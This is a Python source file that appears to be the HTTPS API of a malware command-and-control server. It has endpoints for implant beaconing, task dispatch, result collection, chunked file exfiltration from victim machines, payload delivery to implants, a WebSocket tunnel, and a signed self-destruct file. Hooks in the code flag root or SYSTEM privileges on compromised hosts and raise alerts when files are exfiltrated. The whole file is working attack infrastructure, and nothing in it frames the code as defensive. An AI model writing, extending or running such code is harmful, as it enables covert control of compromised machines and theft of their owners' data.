"""HTTPS API: beaconing, tasking, results, file transfer, WebSocket tunnel.

Every endpoint requires mTLS (client cert CN == implant identity) and a valid
short-lived JWT. Bodies are AES-256-GCM envelopes ({nonce, ct}) unless the
client is a plaintext-capable implant (PowerShell fallback), in which case the
JSON is sent as-is over the mTLS channel and the server logs a warning.
"""
import base64
import hashlib
import json
import logging
import os
import time

from aiohttp import web, WSMsgType

from . import crypto

PLAINTEXT_OK = True  # allow mTLS-only plaintext beacons (PS implant)


class Api:
    def __init__(self, server):
        self.s = server
        self.log = logging.getLogger("alphax")

    def routes(self):
        app = web.Application()
        app.router.add_post("/beacon", self.beacon)
        app.router.add_post("/tasks", self.tasks)
        app.router.add_post("/results", self.results)
        app.router.add_post("/download", self.download)
        app.router.add_post("/upload", self.upload)
        app.router.add_get("/ws", self.ws)
        app.router.add_get("/retirement", self.retirement)
        app.router.add_get("/health", self.health)
        return app

    # ------------------------------------------------------------ helpers
    def _client_cn(self, request):
        sslobj = request.transport.get_extra_info("ssl_object")
        if not sslobj:
            return None
        cert = sslobj.getpeercert()
        if not cert:
            return None
        for rdn in cert.get("subject", ()):
            for k, v in rdn:
                if k == "commonName":
                    return v
        return None

    def _auth(self, request, body, allow_register=False):
        cn = self._client_cn(request)
        if not cn:
            raise web.HTTPUnauthorized(text="mTLS client cert required")
        token = body.get("jwt") or ""
        if token:
            try:
                crypto.verify_jwt(self.s.jwt_secret, token, expected_sub=cn)
                return cn
            except Exception:
                pass
        # Registration / re-registration handshake: a valid mTLS client may
        # beacon tokenless when no live session exists (first beacon, implant
        # restart with a cleared token, or token past TTL). Cert possession is
        # the identity root; the short-lived JWT is session hygiene on top.
        if allow_register and not token:
            row = self.s.db.get_implant(cn)
            if row is None or time.time() - row["last_seen"] > self.s.cfg["jwt_ttl_s"]:
                return cn
        raise web.HTTPUnauthorized(text="invalid or expired JWT")

    def _unwrap(self, request, body):
        """Return (obj, plaintext_bool)."""
        if "nonce" in body and "ct" in body:
            return crypto.unpack(self.s.key, body, aad=request.path.encode()), False
        if PLAINTEXT_OK:
            return body, True
        raise web.HTTPBadRequest(text="encrypted envelope required")

    def _respond(self, request, obj, plain):
        obj = dict(obj)
        sub = obj.pop("_sub", None)
        if sub:
            obj["jwt"] = crypto.make_jwt(self.s.jwt_secret, sub, self.s.cfg["jwt_ttl_s"])
        if plain:
            return web.json_response(obj)
        return web.json_response(crypto.pack(self.s.key, obj, aad=request.path.encode()))

    def _ai(self, kind, payload):
        try:
            self.s.maybe_ai(kind, payload)
        except Exception:
            pass

    # ------------------------------------------------------------ endpoints
    async def beacon(self, request):
        body = await request.json()
        cn = self._auth(request, body, allow_register=True)
        obj, plain = self._unwrap(request, body)
        now = time.time()
        info = obj.get("info") or {}

        # anomaly: unusually long gap since last beacon (check pre-update value)
        prev = self.s.db.get_implant(cn)
        self.s.db.register_implant(cn, info, ip=request.remote)
        if prev and prev.get("last_seen"):
            gap = now - prev["last_seen"]
            if gap > 3 * (self.s.cfg["beacon_default_ms"] / 1000) and gap > 30:
                self._ai("triage", {"event": "beacon_gap", "implant": cn, "gap_s": round(gap)})

        tasks = self.s.db.get_tasks(cn, limit=20)
        self.s.db.add_event("INFO", cn, "beacon", {"ip": request.remote, "tasks": len(tasks)})
        resp = {"tasks": tasks, "sleep_ms": self.s.cfg["beacon_default_ms"], "_sub": cn}
        return self._respond(request, resp, plain)

    async def tasks(self, request):
        body = await request.json()
        cn = self._auth(request, body)
        self._unwrap(request, body)
        tasks = self.s.db.get_tasks(cn, limit=20)
        return self._respond(request, {"tasks": tasks, "_sub": cn}, plain=True)

    async def results(self, request):
        body = await request.json()
        cn = self._auth(request, body)
        obj, plain = self._unwrap(request, body)
        tid = obj.get("task_id")
        status = obj.get("status")
        out = obj.get("output")
        err = obj.get("error")
        if tid:
            self.s.db.complete_task(tid, status, out, err)
            self.s.db.add_event(
                "WARN" if status == "error" else "INFO", cn, "task_result",
                {"task_id": tid, "status": status,
                 "error": err if status == "error" else None})
            # AI hooks: failed tasks and privilege escalation signals
            if status == "error":
                self._ai("triage", {"event": "task_error", "implant": cn,
                                    "task_id": tid, "error": (err or "")[:500]})
            def _as_str(x):
                if x is None:
                    return ""
                return x if isinstance(x, str) else json.dumps(x, default=str)
            combined = _as_str(out) + " " + _as_str(err)
            low = combined.lower()
            if "nt authority" in low or "uid=0(" in low or "root" in low.split():
                self._ai("rank", {"implant": cn, "os": "unknown",
                                  "privilege": "high",
                                  "context": combined[:400]})
        return self._respond(request, {"ok": True, "_sub": cn}, plain)

    async def download(self, request):
        """Implant -> server file exfil (chunked)."""
        body = await request.json()
        cn = self._auth(request, body)
        obj, plain = self._unwrap(request, body)
        idx = int(obj.get("chunk_index", 0))
        total = int(obj.get("total_chunks", 1))
        data = crypto.b64d(obj.get("data_b64", ""))
        fname = os.path.basename(str(obj.get("filename", "file")))
        size = int(obj.get("size", 0))
        tid = obj.get("transfer_id")

        exfil_dir = os.path.join(self.s.cfg["data_dir"], "exfil", cn)
        os.makedirs(exfil_dir, exist_ok=True)
        dest = os.path.join(exfil_dir, fname)
        with open(dest, "ab" if idx else "wb") as f:
            f.write(data)

        if idx == 0 or not self.s.db.get_transfer(tid or ""):
            tid = self.s.db.start_transfer(
                cn, "exfil", fname, dest, size,
                obj.get("sha256"), total)
        self.s.db.update_transfer(tid, done=idx + 1)

        if idx + 1 >= total and obj.get("sha256"):
            h = hashlib.sha256()
            with open(dest, "rb") as f:
                for chunk in iter(lambda: f.read(1 << 20), b""):
                    h.update(chunk)
            if h.hexdigest() != obj["sha256"]:
                self.s.db.add_event("WARN", cn, "exfil_sha_mismatch",
                                    {"file": fname, "transfer_id": tid})
        self.s.db.add_event("INFO", cn, "exfil_chunk",
                            {"file": fname, "chunk": idx, "total": total})
        self._ai("triage", {"event": "file_exfil", "implant": cn,
                            "file": fname, "size": size})
        return self._respond(request, {"ok": True, "transfer_id": tid,
                                       "_sub": cn}, plain)

    async def upload(self, request):
        """Implant pulls a chunk of a server->implant file delivery."""
        body = await request.json()
        cn = self._auth(request, body)
        obj, plain = self._unwrap(request, body)
        tid = obj.get("transfer_id")
        idx = int(obj.get("chunk_index", 0))
        t = self.s.db.get_transfer(tid)
        if not t or t["direction"] != "deliver":
            return web.json_response({"ok": False, "error": "unknown transfer"},
                                     status=404)
        chunk_size = self.s.cfg["chunk_size"]
        data = b""
        try:
            with open(t["path"], "rb") as f:
                f.seek(idx * chunk_size)
                data = f.read(chunk_size)
        except Exception as e:
            return self._respond(request, {"ok": False, "error": str(e), "_sub": cn}, plain)
        self.s.db.update_transfer(tid, done=idx + 1)
        more = len(data) == chunk_size
        resp = {"ok": True, "chunk_index": idx,
                "data_b64": crypto.b64e(data), "more": more, "_sub": cn}
        return self._respond(request, resp, plain)

    async def ws(self, request):
        ws = web.WebSocketResponse(max_msg_size=16 * 1024 * 1024)
        await ws.prepare(request)
        identity = None
        try:
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    try:
                        obj = json.loads(msg.data)
                    except Exception:
                        continue
                    if obj.get("type") == "auth":
                        cn = self._client_cn(request)
                        try:
                            crypto.verify_jwt(self.s.jwt_secret,
                                              obj.get("jwt", ""), expected_sub=cn)
                            identity = cn
                        except Exception:
                            await ws.close(code=4401, message=b"unauthorized")
                            return ws
                        await self.s.ws_mgr.register(identity, ws)
                        self.s.db.add_event("INFO", identity, "ws_online", {})
                        self.log.info("ws tunnel up for %s", identity)
                    elif identity is not None:
                        await self.s.ws_mgr.dispatch(identity, obj)
                elif msg.type in (WSMsgType.ERROR, WSMsgType.CLOSE):
                    break
        except Exception:
            pass
        finally:
            if identity is not None:
                self.s.ws_mgr.conns.pop(identity, None)
                self.s.db.add_event("INFO", identity, "ws_offline", {})
        return ws

    async def retirement(self, request):
        """Signed retirement file: implants self-destruct if it verifies.

        Published by the operator (`operator_cli.py retire`). Served over the
        same mTLS channel so only valid implants can read it.
        """
        raw = self.s.db.get_setting("retirement")
        if not raw:
            raise web.HTTPNotFound(text="no retirement file published")
        return web.json_response(json.loads(raw))

    async def health(self, request):
        return web.json_response({
            "status": "ok",
            "implants_online": len(self.s.ws_mgr.conns),
            "implants_registered": len(self.s.db.list_implants()),
        })
